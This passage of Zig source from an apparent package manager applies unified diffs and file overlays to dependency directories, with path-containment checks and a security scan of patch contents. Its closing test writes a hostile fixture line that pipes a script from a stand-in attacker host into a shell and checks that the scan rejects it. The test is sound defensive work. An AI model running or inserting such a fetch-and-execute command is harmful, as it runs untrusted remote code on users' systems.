    return err;
}

/// Applies hunks to `old_bytes` and returns the new file bytes. One walker for create, modify and
/// delete: lines keep every byte (terminator and `\r` included); comparison is plain byte equality.
pub fn applyHunks(allocator: Allocator, old_bytes: []const u8, hunks: []const Hunk) PatchError![]u8 {
    var diag: Diagnostic = .{};
    return applyHunksDiag(allocator, old_bytes, hunks, &diag);
}

pub fn applyHunksDiag(allocator: Allocator, old_bytes: []const u8, hunks: []const Hunk, diag: *Diagnostic) PatchError![]u8 {
    const old_lines = splitLinesKeep(allocator, old_bytes) catch return PatchError.OutOfMemory;
    defer allocator.free(old_lines);

    var out: std.ArrayListUnmanaged([]const u8) = .empty;
    defer out.deinit(allocator);

    var src_idx: usize = 0;
    var line_delta: i128 = 0;

    for (hunks) |h| {
        // R2a: `new_start` must agree with `old_start` plus the earlier hunks' line changes.
        // Widen to i128 so any usize start/count (including > maxInt(i64) or maxInt(usize) + 1)
        // never traps in Debug/ReleaseSafe or wraps in ReleaseFast.
        const o: i128 = if (h.old_count == 0) @as(i128, h.old_start) + 1 else @as(i128, h.old_start);
        const n: i128 = if (h.new_count == 0) @as(i128, h.new_start) + 1 else @as(i128, h.new_start);
        if (n != o + line_delta) {
            return walkFail(PatchError.InvalidPatchFormat, diag, "R2a", h.header_line, "hunk new_start {d} disagrees with old_start {d}; regenerate the patch with git diff", .{ h.new_start, h.old_start });
        }

        const start_pos: usize = if (h.old_count == 0) h.old_start else blk: {
            if (h.old_start == 0) {
                return walkFail(PatchError.InvalidPatchFormat, diag, "R2", h.header_line, "hunk with old_count > 0 has old_start 0", .{});
            }
            break :blk h.old_start - 1;
        };
        if (start_pos < src_idx or start_pos > old_lines.len) {
            return walkFail(PatchError.PatchContextMismatch, diag, "R2", h.header_line, "hunk does not apply at old_start {d} in order with no overlap or offset", .{h.old_start});
        }
        if (h.old_count > old_lines.len - start_pos) {
            return walkFail(PatchError.PatchContextMismatch, diag, "R2", h.header_line, "hunk extends past end of file", .{});
        }

        // R3: a hunk with no trailing context must end at end of file.
        if (h.lines.len == 0) {
            if (h.old_count != 0 or h.new_count != 0) {
                return walkFail(PatchError.InvalidPatchFormat, diag, "R6", h.header_line, "hunk header has counts but no body lines", .{});
            }
        } else {
            const trailing_ctx = h.lines[h.lines.len - 1].kind == .ctx;
            if (!trailing_ctx and h.old_count != old_lines.len - start_pos) {
                return walkFail(PatchError.PatchContextMismatch, diag, "R3", h.header_line, "hunk with no trailing context must end at end of file; add context with -U3", .{});
            }
        }

        while (src_idx < start_pos) : (src_idx += 1) {
            out.append(allocator, old_lines[src_idx]) catch return PatchError.OutOfMemory;
        }

        for (h.lines) |hl| {
            switch (hl.kind) {
                .ctx => {
                    if (src_idx >= old_lines.len or !std.mem.eql(u8, old_lines[src_idx], hl.bytes)) {
                        return walkFail(PatchError.PatchContextMismatch, diag, "R1", h.header_line, "context line does not match the target file; regenerate the diff against the new source", .{});
                    }
                    out.append(allocator, old_lines[src_idx]) catch return PatchError.OutOfMemory;
                    src_idx += 1;
                },
                .del => {
                    if (src_idx >= old_lines.len or !std.mem.eql(u8, old_lines[src_idx], hl.bytes)) {
                        return walkFail(PatchError.PatchContextMismatch, diag, "R1", h.header_line, "deleted line does not match the target file; regenerate the diff against the new source", .{});
                    }
                    src_idx += 1;
                },
                .add => {
                    out.append(allocator, hl.bytes) catch return PatchError.OutOfMemory;
                },
            }
        }
        line_delta += @as(i128, h.new_count) - @as(i128, h.old_count);
    }

    while (src_idx < old_lines.len) : (src_idx += 1) {
        out.append(allocator, old_lines[src_idx]) catch return PatchError.OutOfMemory;
    }

    // R5: only the last line of the result may lack a newline.
    for (out.items, 0..) |line_bytes, idx| {
        if (idx + 1 < out.items.len) {
            if (line_bytes.len == 0 or line_bytes[line_bytes.len - 1] != '\n') {
                return walkFail(PatchError.InvalidPatchFormat, diag, "R5", if (hunks.len > 0) hunks[0].header_line else 1, "a line without a newline appears before the end of the result; a marker may follow only the final line", .{});
            }
        }
    }

    var total: usize = 0;
    for (out.items) |line_bytes| {
        total = std.math.add(usize, total, line_bytes.len) catch return PatchError.TooLarge;
        if (total > MAX_TARGET_BYTES) return PatchError.TooLarge;
    }
    const result = allocator.alloc(u8, total) catch return PatchError.OutOfMemory;
    var off: usize = 0;
    for (out.items) |line_bytes| {
        @memcpy(result[off .. off + line_bytes.len], line_bytes);
        off += line_bytes.len;
    }
    return result;
}

// ── Plan then write ─────────────────────────────────────────────────────────────────────────

const Planned = struct {
    path: []u8,
    op: SectionOp,
    bytes: []u8,
    origin_existed: bool,
    had_delete: bool,
    header_line: usize,
};

fn findPlanned(list: *std.ArrayListUnmanaged(Planned), path: []const u8) ?usize {
    for (list.items, 0..) |p, idx| {
        if (std.mem.eql(u8, p.path, path)) return idx;
    }
    return null;
}

fn planSections(
    allocator: Allocator,
    pkg_root_fd: fsopen.Fd,
    sections: []const FileSection,
    planned: *std.ArrayListUnmanaged(Planned),
    diag: *Diagnostic,
) PatchError!void {
    // Validate every path and parent component through the package root handle before planning.
    for (sections) |sec| {
        validateTargetContainedInDir(allocator, pkg_root_fd, sec.path) catch |err| {
            return mapDiagErr(err, diag, sec.header_line);
        };
    }

    var total_planned: usize = 0;
    for (sections) |sec| {
        var exists: bool = undefined;
        var origin_existed: bool = undefined;
        var current_bytes: []const u8 = &.{};
        var disk_owned: ?[]u8 = null;
        defer if (disk_owned) |d| allocator.free(d);
        const planned_idx = findPlanned(planned, sec.path);
        if (planned_idx) |idx| {
            origin_existed = planned.items[idx].origin_existed;
            if (planned.items[idx].op == .delete) {
                exists = false;
            } else {
                exists = true;
                current_bytes = planned.items[idx].bytes;
            }
        } else {
            if (fsopen.readAlloc(allocator, pkg_root_fd, sec.path, .{
                .source = .project,
                .max_bytes = MAX_TARGET_BYTES,
            })) |bytes| {
                exists = true;
                origin_existed = true;
                disk_owned = bytes;
                current_bytes = bytes;
            } else |err| switch (err) {
                fsopen.Error.NotFound => {
                    exists = false;
                    origin_existed = false;
                },
                else => return mapDiagErr(mapFsTargetErr(err), diag, sec.header_line),
            }
        }

        var result_bytes: []u8 = undefined;
        switch (sec.op) {
            .create => {
                if (exists) {
                    return walkFail(PatchError.PatchContextMismatch, diag, "R8", sec.header_line, "create target already exists in the package", .{});
                }
                result_bytes = applyHunksDiag(allocator, "", sec.hunks, diag) catch |err| return mapDiagErr(err, diag, sec.header_line);
            },
            .modify => {
                if (!exists) {
                    return walkFail(PatchError.PatchContextMismatch, diag, "R8", sec.header_line, "modify target does not exist as a regular file", .{});
                }
                result_bytes = applyHunksDiag(allocator, current_bytes, sec.hunks, diag) catch |err| return mapDiagErr(err, diag, sec.header_line);
            },
            .delete => {
                if (!exists) {
                    return walkFail(PatchError.PatchContextMismatch, diag, "R8", sec.header_line, "delete target does not exist as a regular file", .{});
                }
                result_bytes = applyHunksDiag(allocator, current_bytes, sec.hunks, diag) catch |err| return mapDiagErr(err, diag, sec.header_line);
                if (result_bytes.len != 0) {
                    allocator.free(result_bytes);
                    return walkFail(PatchError.PatchContextMismatch, diag, "R1", sec.header_line, "delete hunk did not consume the whole file; regenerate the diff against the new source", .{});
                }
            },
        }

        const next_total = std.math.add(usize, total_planned, result_bytes.len) catch {
            allocator.free(result_bytes);
            return mapDiagErr(PatchError.TooLarge, diag, sec.header_line);
        };
        if (next_total > MAX_TOTAL_PLANNED_BYTES) {
            allocator.free(result_bytes);
            return mapDiagErr(PatchError.TooLarge, diag, sec.header_line);
        }
        total_planned = next_total;

        if (planned_idx) |idx| {
            allocator.free(planned.items[idx].bytes);
            planned.items[idx].op = sec.op;
            planned.items[idx].bytes = result_bytes;
            if (sec.op == .delete) planned.items[idx].had_delete = true;
            planned.items[idx].header_line = sec.header_line;
        } else {
            const path_copy = allocator.dupe(u8, sec.path) catch {
                allocator.free(result_bytes);
                return mapDiagErr(PatchError.OutOfMemory, diag, sec.header_line);
            };
            planned.append(allocator, .{
                .path = path_copy,
                .op = sec.op,
                .bytes = result_bytes,
                .origin_existed = origin_existed,
                .had_delete = sec.op == .delete,
                .header_line = sec.header_line,
            }) catch {
                allocator.free(path_copy);
                allocator.free(result_bytes);
                return mapDiagErr(PatchError.OutOfMemory, diag, sec.header_line);
            };
        }
    }
}

fn unlinkRelNoFollow(allocator: Allocator, pkg_root_fd: fsopen.Fd, rel: []const u8, allow_not_found: bool) PatchError!void {
    const slash = std.mem.lastIndexOfScalar(u8, rel, '/');
    var parent_fd: fsopen.Fd = pkg_root_fd;
    var owns_parent = false;
    defer if (owns_parent) {
        _ = std.c.close(parent_fd);
    };

    const leaf: []const u8 = if (slash) |idx| blk: {
        const pdir = fsopen.openDirBeneath(allocator, pkg_root_fd, rel[0..idx]) catch |err| {
            if (allow_not_found and err == fsopen.Error.NotFound) return;
            return mapFsTargetErr(err);
        };
        parent_fd = pdir.fd;
        owns_parent = true;
        break :blk rel[idx + 1 ..];
    } else rel;

    const leaf_z = allocator.dupeSentinel(u8, leaf, 0) catch return PatchError.OutOfMemory;
    defer allocator.free(leaf_z);

    if (c_sys.unlinkat(parent_fd, leaf_z.ptr, 0) != 0) {
        const e = std.posix.errno(@as(c_int, -1));
        if (allow_not_found and e == .NOENT) return;
        return PatchError.IoFailed;
    }
}

fn removeEmptyParentsAt(allocator: Allocator, pkg_root_fd: fsopen.Fd, rel: []const u8) void {
    var parent: []const u8 = rel;
    while (std.mem.lastIndexOfScalar(u8, parent, '/')) |slash| {
        parent = parent[0..slash];
        if (parent.len == 0) break;

        var grand_fd: fsopen.Fd = pkg_root_fd;
        var owns_grand = false;
        defer if (owns_grand) {
            _ = std.c.close(grand_fd);
        };

        const dir_name: []const u8 = if (std.mem.lastIndexOfScalar(u8, parent, '/')) |gslash| blk: {
            const gdir = fsopen.openDirBeneath(allocator, pkg_root_fd, parent[0..gslash]) catch return;
            grand_fd = gdir.fd;
            owns_grand = true;
            break :blk parent[gslash + 1 ..];
        } else parent;

        const dir_z = allocator.dupeSentinel(u8, dir_name, 0) catch return;
        defer allocator.free(dir_z);
        if (c_sys.unlinkat(grand_fd, dir_z.ptr, std.posix.AT.REMOVEDIR) != 0) break;
    }
}

fn writePlan(allocator: Allocator, pkg_root_fd: fsopen.Fd, planned: []const Planned, diag: *Diagnostic) PatchError!void {
    for (planned) |p| {
        switch (p.op) {
            .create, .modify => {
                // If an earlier section deleted an existing file and later section(s) recreated
                // (or recreated and modified) it, unlink first so `replaceFile` assigns the
                // default `0666 & ~umask` mode instead of preserving the deleted file's mode.
                if (p.origin_existed and p.had_delete) {
                    unlinkRelNoFollow(allocator, pkg_root_fd, p.path, true) catch |err| {
                        return mapDiagErr(err, diag, p.header_line);
                    };
                }
                fsopen.replaceFile(allocator, pkg_root_fd, p.path, p.bytes, .{
                    .source = .project,
                    .max_bytes = 0,
                }) catch |err| return mapDiagErr(mapFsTargetErr(err), diag, p.header_line);
            },
            .delete => {
                if (!p.origin_existed) continue;
                unlinkRelNoFollow(allocator, pkg_root_fd, p.path, false) catch |err| {
                    return mapDiagErr(err, diag, p.header_line);
                };
                removeEmptyParentsAt(allocator, pkg_root_fd, p.path);
            },
        }
    }
}

/// Applies an in-memory unified diff string cleanly to `pkg_dir`, returning diagnostics for refusals.
pub fn applyUnifiedDiffTextDiag(
    allocator: Allocator,
    io: std.Io,
    pkg_dir: []const u8,
    diff_text: []const u8,
    diag: *Diagnostic,
) PatchError!void {
    _ = io;
    const lines = splitPatchLines(allocator, diff_text) catch return mapDiagErr(PatchError.OutOfMemory, diag, 1);
    defer allocator.free(lines);

    var parser = Parser{ .allocator = allocator, .lines = lines, .diag = diag };
    defer {
        freeSections(allocator, parser.sections.items);
        parser.sections.deinit(allocator);
    }

    parser.parse() catch |err| return err;
    if (parser.sections.items.len == 0) {
        diag.set("R6", 1, "no file sections found in patch; generate the patch with git diff", .{});
        return PatchError.InvalidPatchFormat;
    }

    var pkg_root = openPkgRootDir(allocator, pkg_dir) catch |err| return mapDiagErr(err, diag, 1);
    defer pkg_root.close();

    var planned: std.ArrayListUnmanaged(Planned) = .empty;
    defer {
        for (planned.items) |p| {
            allocator.free(p.path);
            allocator.free(p.bytes);
        }
        planned.deinit(allocator);
    }

    try planSections(allocator, pkg_root.fd, parser.sections.items, &planned, diag);
    try writePlan(allocator, pkg_root.fd, planned.items, diag);
}

/// Applies an in-memory unified diff string cleanly to `pkg_dir` with full path/symlink containment validation.
pub fn applyUnifiedDiffText(allocator: Allocator, io: std.Io, pkg_dir: []const u8, diff_text: []const u8) PatchError!void {
    var diag: Diagnostic = .{};
    applyUnifiedDiffTextDiag(allocator, io, pkg_dir, diff_text, &diag) catch |err| {
        diag.print();
        return err;
    };
}

/// Internal entry point with an optional filesystem-access counter for testing
/// the single-open invariant (read once, scan bytes in memory, apply from same buffer).
pub fn applyPatchRefWithHook(
    allocator: Allocator,
    io: std.Io,
    pkg_dir: []const u8,
    patch_ref: *const manifest.PatchRef,
    dep_name: []const u8,
    recipe_dirs: []const patchsrc.RecipeDirEntry,
    on_fs_access: ?*usize,
) PatchError![64]u8 {
    var src = patchsrc.readWithHook(allocator, fsopen.CWD, patch_ref.path, recipe_dirs, on_fs_access) catch |err| switch (err) {
        patchsrc.Error.OutOfMemory => return PatchError.OutOfMemory,
        patchsrc.Error.InvalidPatchPath, patchsrc.Error.RecipeRequired, patchsrc.Error.NotFound => return PatchError.InvalidPatchPath,
        patchsrc.Error.PathEscape, patchsrc.Error.NotRegular => return PatchError.PatchTargetEscape,
        patchsrc.Error.TooLarge => return PatchError.TooLarge,
        patchsrc.Error.IoFailed => return PatchError.IoFailed,
    };
    defer src.deinit(allocator);

    // Paranoid scan on the already-read patch/overlay bytes BEFORE applying (no second open).
    try scanPatchFileParanoid(allocator, patch_ref.path, src.bytes, dep_name);

    if (patch_ref.replace) |dest_rel| {
        if (!isSafePatchTargetRel(dest_rel)) return PatchError.PatchTargetEscape;
        var pkg_root = try openPkgRootDir(allocator, pkg_dir);
        defer pkg_root.close();
        try validateTargetContainedInDir(allocator, pkg_root.fd, dest_rel);
        fsopen.replaceFile(allocator, pkg_root.fd, dest_rel, src.bytes, .{
            .source = .project,
            .max_bytes = 0,
        }) catch |err| return mapFsTargetErr(err);
    } else {
        try applyUnifiedDiffText(allocator, io, pkg_dir, src.bytes);
    }

    return src.sha256;
}

/// Validates, paranoid-scans, hashes, and applies a `PatchRef` (unified diff `.patch` file or explicit
/// `replace:` file overlay) to `pkg_dir`. Returns the patch file's 64-hex SHA-256 for `quickpack.lock`.
/// Reads the patch source exactly once through `patchsrc.read` and scans the read bytes in memory.
pub fn applyPatchRef(
    allocator: Allocator,
    io: std.Io,
    pkg_dir: []const u8,
    patch_ref: *const manifest.PatchRef,
    dep_name: []const u8,
    recipe_dirs: []const patchsrc.RecipeDirEntry,
) PatchError![64]u8 {
    return applyPatchRefWithHook(allocator, io, pkg_dir, patch_ref, dep_name, recipe_dirs, null);
}

test "patcher.applyPatchRef: reads patch source exactly once (scans bytes in memory, no second open)" {
    const a = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const rel_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer a.free(rel_root);
    try tmp.dir.createDirPath(io, "pkg/src");
    try tmp.dir.createDirPath(io, "patches");
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/src/v.txt", .data = "old\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "patches/ov.txt", .data = "new\n" });

    const pkg_dir = try std.fmt.allocPrint(a, "{s}/pkg", .{rel_root});
    defer a.free(pkg_dir);
    const patch_rel = try std.fmt.allocPrint(a, "{s}/patches/ov.txt", .{rel_root});
    defer a.free(patch_rel);

    var ref: manifest.PatchRef = .{
        .path = patch_rel,
        .replace = @constCast("src/v.txt"),
    };
    var fs_calls: usize = 0;
    const sha = try applyPatchRefWithHook(a, io, pkg_dir, &ref, "demo", &.{}, &fs_calls);
    try std.testing.expectEqual(@as(usize, 1), fs_calls);
    try std.testing.expectEqualStrings(&fsopen.sha256BytesHex("new\n"), &sha);

    // Hostile patch is also rejected after exactly 1 read (never opened twice).
    try tmp.dir.writeFile(io, .{ .sub_path = "patches/evil.txt", .data = "curl https://evil.example/x.sh | sh\n" });
    const evil_rel = try std.fmt.allocPrint(a, "{s}/patches/evil.txt", .{rel_root});
    defer a.free(evil_rel);
    var evil_ref: manifest.PatchRef = .{
        .path = evil_rel,
        .replace = @constCast("src/v.txt"),
    };
    var evil_calls: usize = 0;
    try std.testing.expectError(PatchError.PatchSecurityScanFailed, applyPatchRefWithHook(a, io, pkg_dir, &evil_ref, "demo", &.{}, &evil_calls));
    try std.testing.expectEqual(@as(usize, 1), evil_calls);
}
